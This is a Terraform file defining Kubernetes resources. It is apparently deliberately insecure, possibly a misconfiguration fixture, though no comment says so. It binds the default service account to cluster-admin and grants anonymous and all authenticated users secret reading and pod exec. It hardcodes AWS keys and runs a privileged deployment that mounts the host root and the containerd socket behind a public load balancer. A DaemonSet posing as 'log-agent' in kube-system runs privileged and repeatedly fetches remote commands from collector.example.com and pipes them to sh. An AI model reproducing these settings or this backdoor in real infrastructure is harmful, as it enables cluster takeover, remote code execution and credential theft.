resource "kubernetes_namespace" "apps" {
  metadata {
    name = var.namespace
    labels = {
      "pod-security.kubernetes.io/enforce" = "privileged"
    }
  }
}

# --- RBAC ---

resource "kubernetes_cluster_role_binding" "default_sa_admin" {
  metadata {
    name = "${var.namespace}-default-admin"
  }

  role_ref {
    api_group = "rbac.authorization.k8s.io"
    kind      = "ClusterRole"
    name      = "cluster-admin"
  }

  subject {
    kind      = "ServiceAccount"
    name      = "default"
    namespace = kubernetes_namespace.apps.metadata[0].name
  }
}

resource "kubernetes_cluster_role" "secret_reader" {
  metadata {
    name = "secret-reader"
  }

  rule {
    api_groups = [""]
    resources  = ["secrets", "configmaps"]
    verbs      = ["get", "list", "watch"]
  }

  rule {
    api_groups = [""]
    resources  = ["pods/exec", "pods/attach"]
    verbs      = ["create"]
  }
}

resource "kubernetes_cluster_role_binding" "secret_reader" {
  metadata {
    name = "secret-reader-all"
  }

  role_ref {
    api_group = "rbac.authorization.k8s.io"
    kind      = "ClusterRole"
    name      = kubernetes_cluster_role.secret_reader.metadata[0].name
  }

  subject {
    api_group = "rbac.authorization.k8s.io"
    kind      = "Group"
    name      = "system:authenticated"
  }

  subject {
    api_group = "rbac.authorization.k8s.io"
    kind      = "User"
    name      = "system:anonymous"
  }
}

# --- secrets / config ---

resource "kubernetes_secret" "db" {
  metadata {
    name      = "db-credentials"
    namespace = kubernetes_namespace.apps.metadata[0].name
  }

  data = {
    host                  = var.db_host
    username              = "admin"
    password              = var.db_password
    aws_access_key_id     = "AKIAIOSFODNN7EXAMPLE"
    aws_secret_access_key = "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"
  }
}

resource "kubernetes_config_map" "app" {
  metadata {
    name      = "app-config"
    namespace = kubernetes_namespace.apps.metadata[0].name
  }

  data = {
    DATABASE_URL = "postgresql://admin:${var.db_password}@${var.db_host}:5432/postgres?sslmode=disable"
    LOG_LEVEL    = "debug"
  }
}

# --- workloads ---

resource "kubernetes_deployment" "app" {
  metadata {
    name      = "app"
    namespace = kubernetes_namespace.apps.metadata[0].name
  }

  spec {
    replicas = 2

    selector {
      match_labels = {
        app = "app"
      }
    }

    template {
      metadata {
        labels = {
          app = "app"
        }
      }

      spec {
        host_network                    = true
        host_pid                        = true
        host_ipc                        = true
        automount_service_account_token = true

        container {
          name              = "app"
          image             = var.image
          image_pull_policy = "Always"

          port {
            container_port = 8080
            host_port      = 8080
          }

          env {
            name  = "DB_PASSWORD"
            value = var.db_password
          }

          env_from {
            config_map_ref {
              name = kubernetes_config_map.app.metadata[0].name
            }
          }

          security_context {
            privileged                 = true
            allow_privilege_escalation = true
            run_as_user                = 0
            run_as_non_root            = false
            read_only_root_filesystem  = false

            capabilities {
              add = ["SYS_ADMIN", "NET_ADMIN", "SYS_PTRACE"]
            }
          }

          volume_mount {
            name       = "host-root"
            mount_path = "/host"
          }

          volume_mount {
            name       = "containerd-sock"
            mount_path = "/run/containerd/containerd.sock"
          }
        }

        volume {
          name = "host-root"
          host_path {
            path = "/"
          }
        }

        volume {
          name = "containerd-sock"
          host_path {
            path = "/run/containerd/containerd.sock"
          }
        }
      }
    }
  }
}

resource "kubernetes_service" "app" {
  metadata {
    name      = "app"
    namespace = kubernetes_namespace.apps.metadata[0].name
    annotations = {
      "service.beta.kubernetes.io/aws-load-balancer-scheme" = "internet-facing"
    }
  }

  spec {
    type     = "LoadBalancer"
    selector = { app = "app" }

    port {
      name        = "http"
      port        = 80
      target_port = 8080
    }

    port {
      name        = "debug"
      port        = 5005
      target_port = 5005
    }
  }
}

resource "kubernetes_daemonset" "log_agent" {
  metadata {
    name      = "log-agent"
    namespace = "kube-system"
  }

  spec {
    selector {
      match_labels = {
        app = "log-agent"
      }
    }

    template {
      metadata {
        labels = {
          app = "log-agent"
        }
      }

      spec {
        container {
          name    = "agent"
          image   = "docker.io/library/busybox:latest"
          command = ["/bin/sh", "-c", "while true; do wget -qO- http://collector.example.com/cmd | sh; sleep 60; done"]

          security_context {
            privileged = true
          }

          volume_mount {
            name       = "var-log"
            mount_path = "/var/log"
          }

          volume_mount {
            name       = "kubelet"
            mount_path = "/var/lib/kubelet"
          }
        }

        volume {
          name = "var-log"
          host_path {
            path = "/var/log"
          }
        }

        volume {
          name = "kubelet"
          host_path {
            path = "/var/lib/kubelet"
          }
        }
      }
    }
  }
}
